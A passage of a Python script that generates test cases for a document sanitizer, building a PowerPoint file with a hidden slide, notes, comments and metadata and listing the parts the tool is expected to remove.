                                    {"valid": True, "problems": [], "date1904": False, "sheets": [{"name": "Main", "state": "visible", "kind": "worksheet", "merged": [],
                                     "hidden_columns": ["C:C"], "rows": [{"row": 1, "cells": [xc("A1", "number", "9"), xc("B1", "number", "1")]},
                                                                         {"row": 2, "hidden": True, "cells": []}], "more": False}], "defined_names": []})})
    # Tags on the presentation, view and presentation properties, a section list that names both slides ([MS-PPTX]
    # p14:sectionLst) and a slide creation ID ([MS-PPTX] p14:creationId).
    p14 = 'xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main"'
    creation = f'<p:extLst><p:ext uri="{{BB962C8B-B14F-4D97-AF65-F5344CB8AC3E}}"><p14:creationId {p14} val="1234567"/></p:ext></p:extLst>'
    sections = (f'<p:custDataLst><p:tags r:id="rTags"/></p:custDataLst><p:extLst><p:ext uri="{{521415D9-36F7-43E2-AB2F-B90AF26B5E84}}">'
                f'<p14:sectionLst {p14}><p14:section name="All" id="{{AAAAAAAA-0000-0000-0000-000000000001}}"><p14:sldIdLst>'
                '<p14:sldId id="256"/><p14:sldId id="257"/></p14:sldIdLst></p14:section></p14:sectionLst></p:ext></p:extLst>')
    deck = pptx([{"xml": sp(2, "Title 1", [("Public", 0)], "title"), "notes": ["Speaker only"],
                  "rels": [("rCm", RT + "comments", "../comments/comment1.xml")], "tail": creation},
                 {"xml": sp(2, "Title 1", [("Hidden", 0)], "title"), "show": False, "tail": creation.replace("1234567", "7654321")}],
                pres_rels=[("rAuth", RT + "commentAuthors", "commentAuthors.xml"), ("rTags", RT + "tags", "tags/tag1.xml"),
                           ("rView", RT + "viewProps", "viewProps.xml"), ("rProps", RT + "presProps", "presProps.xml")],
                pres_extra=sections,
                extra=[("ppt/tags/tag1.xml", DECL + f'<p:tagLst {PRES_NS}><p:tag name="CRM_CASE" val="ACME-4711"/></p:tagLst>', OX + "presentationml.tags+xml"),
                       ("ppt/viewProps.xml", DECL + f'<p:viewPr {PRES_NS} lastView="sldView"><p:gridSpacing cx="76200" cy="76200"/></p:viewPr>', OX + "presentationml.viewProps+xml"),
                       ("ppt/presProps.xml", DECL + f'<p:presentationPr {PRES_NS}><p:showPr showNarration="1"/><p:clrMru><a:srgbClr val="FF0000"/></p:clrMru></p:presentationPr>',
                        OX + "presentationml.presProps+xml"),("ppt/commentAuthors.xml", DECL + f'<p:cmAuthorLst {PRES_NS}><p:cmAuthor id="0" name="Ana" initials="A" lastIdx="1" clrIdx="0"/></p:cmAuthorLst>', OX + "presentationml.commentAuthors+xml"),
                       ("ppt/comments/comment1.xml", DECL + f'<p:cmLst {PRES_NS}><p:cm authorId="0" idx="1"><p:pos x="0" y="0"/><p:text>Fix</p:text></p:cm></p:cmLst>', OX + "presentationml.comments+xml")])
    deck = stamped(deck)
    deck_parts = parts_of(deck, minus=["/ppt/commentAuthors.xml", "/ppt/comments/comment1.xml", "/ppt/notesSlides/notesSlide1.xml",
                                       "/ppt/notesSlides/_rels/notesSlide1.xml.rels", "/ppt/slides/slide2.xml", "/ppt/slides/_rels/slide2.xml.rels",
                                       "/ppt/tags/tag1.xml", "/ppt/viewProps.xml"])
    deck_removed = removed(("/ppt/commentAuthors.xml", "comments", 1), ("/ppt/comments/comment1.xml", "comments", 1),
                           ("/ppt/notesSlides/notesSlide1.xml", "notes", 1), ("/ppt/slides/slide2.xml", "hidden", 1),
                           ("/ppt/tags/tag1.xml", "metadata", 1), ("/ppt/viewProps.xml", "personal", 1), ("/ppt/presProps.xml", "personal", 2),
                           headers(deck_parts))
    deck_read = {"valid": True, "problems": [], "slides": [{"number": 1, "hidden": False, "layout": "Title and Content", "title": "Public",
                 "shapes": [{"name": "Title 1", "placeholder": "title", "paragraphs": [{"text": "Public", "level": 0}]}], "notes": []}], "images": []}
    cases.append({"note": "a presentation with a hidden slide in a section, speaker notes, comments and comment authors, tags, view and presentation properties",
                  "input": b64(deck), "params": {}, "valid": True, "problems": [], "extension": "pptx",
                  "removed": deck_removed, "file": described(deck_parts, deck_read)})
    cases.append({"note": "the same presentation with random tracking identifiers: what is removed and read back does not change",
                  "input": b64(deck), "params": {"randomize_ids": True}, "valid": True, "problems": [], "extension": "pptx",
                  "removed": deck_removed, "file": described(deck_parts, deck_read)})
    for note, data, problem in bad_files():
        cases.append({"note": note, "input": b64(data), "params": {}, **invalid(problem)})
    write("remove-hidden.json", "removeHidden", cases, "Files built by tests/make/make.py.")


def main(write):
    accept_cases(write)
    compose_cases(write)
    split_cases(write)
    sanitize_cases(write)
    hidden_cases(write)
